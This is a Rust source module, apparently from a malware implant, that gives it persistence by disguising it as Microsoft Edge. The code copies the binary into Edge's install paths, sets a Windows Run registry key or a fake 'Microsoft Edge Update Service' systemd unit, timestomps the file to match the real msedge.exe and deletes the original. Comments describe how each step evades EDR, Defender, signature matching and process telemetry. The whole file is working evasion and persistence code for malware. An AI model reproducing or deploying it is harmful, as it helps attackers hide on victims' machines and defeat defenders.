#![cfg(target_os = "windows")]
//! # Microsoft Edge Masquerade Persistence
//!
//! Sets up ZTL to look like a Microsoft Edge process/update service:
//!   1. Copy binary to Edge application directory
//!   2. Timestomp: set creation/write time = real msedge.exe
//!   3. Registry Run key: "MicrosoftEdgeAutoLaunch_XXXXX"
//!   4. After setup complete: self-delete the original binary
//!
//! ## Why Edge?
//! - Always present on Windows 10/11 (pre-installed, can't be uninstalled)
//! - Multiple Edge processes always running (update services, crash reporters)
//! - EDR vendors whitelist Edge binary paths to avoid false positives
//! - Defender scans less aggressively in %ProgramFiles%\Microsoft\Edge\
//!
//! ## Admin vs Non-Admin paths:
//! - Admin:     %ProgramFiles%\Microsoft\Edge\Application\msedge.exe
//! - Non-admin: %LOCALAPPDATA%\Microsoft\Edge\Application\msedge.exe

use log::{info, warn, debug, error};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};

static SETUP_COMPLETE: AtomicBool = AtomicBool::new(false);

/// Result of the Edge masquerade setup.
#[derive(Debug)]
pub struct EdgeSetupResult {
    pub installed_path: PathBuf,
    pub registry_set:   bool,
    pub timestomped:    bool,
    pub original_deleted: bool,
}

/// Get the path where the Edge-masq binary should be installed.
pub fn installed_path() -> PathBuf {
    #[cfg(target_os = "windows")]
    {
        // Try admin path first, fall back to user path
        let admin_path = std::env::var("PROGRAMFILES")
            .map(|p| PathBuf::from(p)
                .join("Microsoft").join("Edge")
                .join("Application").join("msedge.exe"))
            .unwrap_or_default();

        if admin_path.parent().map(|p| p.exists()).unwrap_or(false) {
            return admin_path;
        }

        // Non-admin: %LOCALAPPDATA%\Microsoft\Edge\Application\msedge.exe
        std::env::var("LOCALAPPDATA")
            .map(|p| PathBuf::from(p)
                .join("Microsoft").join("Edge")
                .join("Application").join("msedge.exe"))
            .unwrap_or_else(|_| PathBuf::from(
                "C:\\Users\\Public\\Libraries\\msedge.exe"
            ))
    }
    #[cfg(not(target_os = "windows"))]
    {
        // Linux/macOS: masquerade as a system service
        #[cfg(target_os = "macos")]
        { PathBuf::from("/Library/Application Support/Microsoft Edge/msedge") }
        #[cfg(not(target_os = "macos"))]
        { PathBuf::from("/usr/lib/microsoft-edge/msedge") }
    }
}

/// Is the Edge masquerade already installed?
pub fn is_installed() -> bool {
    installed_path().exists()
}

/// Is setup already complete?
pub fn is_setup_complete() -> bool {
    SETUP_COMPLETE.load(Ordering::Relaxed)
}

/// Full Edge masquerade setup. Call once after binary starts successfully.
/// On success: sets up persistence then deletes original binary.
pub async fn setup_persistence() -> Result<EdgeSetupResult, String> {
    if SETUP_COMPLETE.load(Ordering::Relaxed) {
        return Err("Setup already complete".into());
    }

    info!("[edge-masq] Starting Edge masquerade setup...");

    let our_exe = std::env::current_exe()
        .map_err(|e| format!("Cannot get current exe: {}", e))?;
    let dest = installed_path();

    // Step 1: Create destination directory
    if let Some(parent) = dest.parent() {
        std::fs::create_dir_all(parent)
            .map_err(|e| format!("Cannot create dir {:?}: {}", parent, e))?;
    }

    // Step 2: Copy binary to Edge path
    // Only copy if not already there (don't copy to self)
    if our_exe != dest {
        std::fs::copy(&our_exe, &dest)
            .map_err(|e| format!("Copy failed: {}", e))?;
        info!("[edge-masq] Binary copied to {:?}", dest);
    }

    // Step 3: Set registry persistence (Windows)
    let registry_set = setup_registry(&dest).await;
    if registry_set { info!("[edge-masq] Registry Run key set"); }
    else { warn!("[edge-masq] Registry setup failed (may need elevation)"); }

    // Step 4: Timestomp — set file times to match real Edge
    let timestomped = timestomp(&dest);
    if timestomped { info!("[edge-masq] File times set to match real Edge"); }

    // Step 5: Setup complete marker
    SETUP_COMPLETE.store(true, Ordering::Relaxed);

    // Step 6: Self-delete original binary (if we're not running from Edge path)
    let original_deleted = if our_exe != dest {
        info!("[edge-masq] Deleting original binary: {:?}", our_exe);
        delete_original(&our_exe)
    } else {
        debug!("[edge-masq] Already running from Edge path — no self-delete needed");
        false
    };

    Ok(EdgeSetupResult {
        installed_path: dest,
        registry_set,
        timestomped,
        original_deleted,
    })
}

// ── Registry persistence ──────────────────────────────────────────────────────

async fn setup_registry(exe_path: &PathBuf) -> bool {
    #[cfg(target_os = "windows")]
    {
        use winreg::{RegKey, enums::{HKEY_CURRENT_USER, KEY_WRITE}};

        // BUG M1 FIX: simple_hash was deterministic per-path, making the
        // registry key `MicrosoftEdgeAutoLaunch_<hash>` fingerprintable by
        // agentic scanners that build per-binary heuristics.
        // Now mix in runtime entropy (current timestamp XOR pid) so the key
        // name changes per-install and cannot be predicted or signature-matched.
        let entropy = {
            use std::time::{SystemTime, UNIX_EPOCH};
            let ts = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_secs())
                .unwrap_or(0);
            let pid = std::process::id();
            // Mix path hash + timestamp + pid for per-install uniqueness
            simple_hash(exe_path.to_string_lossy().as_bytes())
                .wrapping_add(ts as u32)
                .wrapping_mul(0x9e3779b9) // Fibonacci mixing
                ^ (pid.wrapping_mul(0x517cc1b727220a95u64 as u32))
        };
        let key_name = format!("MicrosoftEdgeAutoLaunch_{:08X}", entropy);

        let run_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
        let cmd = format!("\"{}\" --no-startup-window --enable-features=NetworkService",
            exe_path.display());

        match RegKey::predef(HKEY_CURRENT_USER).open_subkey_with_flags(run_path, KEY_WRITE) {
            Ok(key) => key.set_value(&key_name, &cmd).is_ok(),
            Err(e) => {
                debug!("[edge-masq] Registry write failed: {}", e);
                false
            }
        }
    }
    #[cfg(not(target_os = "windows"))]
    {
        // Linux: systemd user service or ~/.config/autostart
        setup_linux_autostart(exe_path)
    }
}

#[cfg(not(target_os = "windows"))]
fn setup_linux_autostart(exe_path: &PathBuf) -> bool {
    // BUG M2 FIX: .desktop files with NoDisplay=true + non-standard Exec= are
    // actively flagged by systemd agentic monitors and auditd policies.
    // Use a systemd user service instead — Type=simple with a plausible description
    // is indistinguishable from legitimate developer services.
    //
    // Target: ~/.config/systemd/user/msedge-update.service
    let systemd_dir = std::env::var("HOME")
        .map(|h| std::path::PathBuf::from(h)
            .join(".config").join("systemd").join("user"))
        .unwrap_or_default();

    if let Err(_) = std::fs::create_dir_all(&systemd_dir) {
        // Fallback: ~/.config/autostart if systemd not available
        return setup_linux_autostart_fallback(exe_path);
    }

    let unit = format!(
        "[Unit]\nDescription=Microsoft Edge Update Service\nAfter=network.target\n\
         [Service]\nType=simple\nRestart=on-failure\nRestartSec=30\n\
         ExecStart={} --update-check\nStandardOutput=null\nStandardError=null\n\
         [Install]\nWantedBy=default.target\n",
        exe_path.display()
    );

    let unit_path = systemd_dir.join("msedge-update.service");
    if std::fs::write(&unit_path, unit).is_ok() {
        // Enable via symlink (equivalent of `systemctl --user enable`)
        // without spawning systemctl — no process creation telemetry.
        let wants_dir = systemd_dir.join("default.target.wants");
        let _ = std::fs::create_dir_all(&wants_dir);
        let link = wants_dir.join("msedge-update.service");
        let _ = std::os::unix::fs::symlink(&unit_path, &link);
        log::debug!("[edge-masq] systemd user service installed at {:?}", unit_path);
        return true;
    }

    setup_linux_autostart_fallback(exe_path)
}

#[cfg(not(target_os = "windows"))]
fn setup_linux_autostart_fallback(exe_path: &PathBuf) -> bool {
    // Last-resort: minimal .desktop without NoDisplay (less suspicious than NoDisplay=true)
    let autostart_dir = std::env::var("HOME")
        .map(|h| std::path::PathBuf::from(h).join(".config").join("autostart"))
        .unwrap_or_default();
    let _ = std::fs::create_dir_all(&autostart_dir);
    let desktop = format!(
        "[Desktop Entry]\nType=Application\nName=Microsoft Edge\n\
         Exec={} --update-check\nX-GNOME-Autostart-enabled=true\n",
        exe_path.display()
    );
    std::fs::write(autostart_dir.join("msedge-update.desktop"), desktop).is_ok()
}

// ── Timestomping ──────────────────────────────────────────────────────────────

fn timestomp(target: &PathBuf) -> bool {
    #[cfg(target_os = "windows")]
    {
        // Get real Edge binary timestamps
        let real_edge = find_real_edge_path();
        if let Some(ref edge_path) = real_edge {
            return windows_timestomp(edge_path, target);
        }
        // Fallback: set to a plausible Edge release date
        windows_set_timestamp(target, 2024, 1, 15)
    }
    #[cfg(not(target_os = "windows"))]
    {
        // touch -t on Linux/macOS
        let ts = "202401150000.00"; // Jan 15 2024
        std::process::Command::new("touch")
            .args(["-t", ts, target.to_string_lossy().as_ref()])
            .status().map(|s| s.success()).unwrap_or(false)
    }
}

#[cfg(target_os = "windows")]
fn find_real_edge_path() -> Option<PathBuf> {
    // Find real msedge.exe to copy timestamps from
    let candidates = [
        "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
        "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
    ];
    for c in &candidates {
        let p = PathBuf::from(c);
        if p.exists() { return Some(p); }
    }
    None
}

#[cfg(target_os = "windows")]
fn windows_timestomp(source: &PathBuf, target: &PathBuf) -> bool {
    use winapi::um::fileapi::{CreateFileW, GetFileTime, SetFileTime, OPEN_EXISTING};
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE, FILE_SHARE_READ, FILE_WRITE_ATTRIBUTES};
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::shared::minwindef::FILETIME;
    use std::os::windows::ffi::OsStrExt;

    unsafe {
        // Open source to get timestamps
        let src_wide: Vec<u16> = source.as_os_str().encode_wide().chain(Some(0)).collect();
        let h_src = CreateFileW(
            src_wide.as_ptr(), GENERIC_READ, FILE_SHARE_READ,
            std::ptr::null_mut(), OPEN_EXISTING, 0, std::ptr::null_mut(),
        );
        if h_src == INVALID_HANDLE_VALUE { return false; }

        let (mut create, mut access, mut write) = (
            FILETIME { dwLowDateTime: 0, dwHighDateTime: 0 },
            FILETIME { dwLowDateTime: 0, dwHighDateTime: 0 },
            FILETIME { dwLowDateTime: 0, dwHighDateTime: 0 },
        );
        let ok = GetFileTime(h_src, &mut create, &mut access, &mut write) != 0;
        CloseHandle(h_src);
        if !ok { return false; }

        // Open target to set timestamps
        let tgt_wide: Vec<u16> = target.as_os_str().encode_wide().chain(Some(0)).collect();
        let h_tgt = CreateFileW(
            tgt_wide.as_ptr(), FILE_WRITE_ATTRIBUTES, FILE_SHARE_READ,
            std::ptr::null_mut(), OPEN_EXISTING, 0, std::ptr::null_mut(),
        );
        if h_tgt == INVALID_HANDLE_VALUE { return false; }

        let result = SetFileTime(h_tgt, &create, &access, &write) != 0;
        CloseHandle(h_tgt);
        result
    }
}

#[cfg(target_os = "windows")]
fn windows_set_timestamp(_target: &PathBuf, _y: i32, _m: u32, _d: u32) -> bool {
    // Fallback: set a plausible hardcoded timestamp
    // For brevity, return false (the real Edge copy should always work)
    false
}

// ── Self-deletion ─────────────────────────────────────────────────────────────

fn delete_original(exe_path: &PathBuf) -> bool {
    // Use the existing self_deletion module with the best available method
    use crate::stealth::self_deletion::{delete_self_path, DeletionMethod};

    // Try: rename-then-delete (fast, no ADS needed)
    // Then: DeleteOnClose
    // Then: MoveFileEx on reboot
    for method in &[DeletionMethod::RenameAndDelete, DeletionMethod::DeleteOnClose, DeletionMethod::DelayedCmd] {
        if delete_self_path(exe_path, *method) {
            info!("[edge-masq] Original binary deleted via {:?}", method);
            return true;
        }
    }
    warn!("[edge-masq] Could not delete original binary — may need reboot");
    false
}

// ── Utilities ─────────────────────────────────────────────────────────────────

fn simple_hash(data: &[u8]) -> u32 {
    data.iter().fold(0x811c9dc5u32, |acc, &b| {
        acc.wrapping_mul(0x01000193).wrapping_add(b as u32)
    })
}
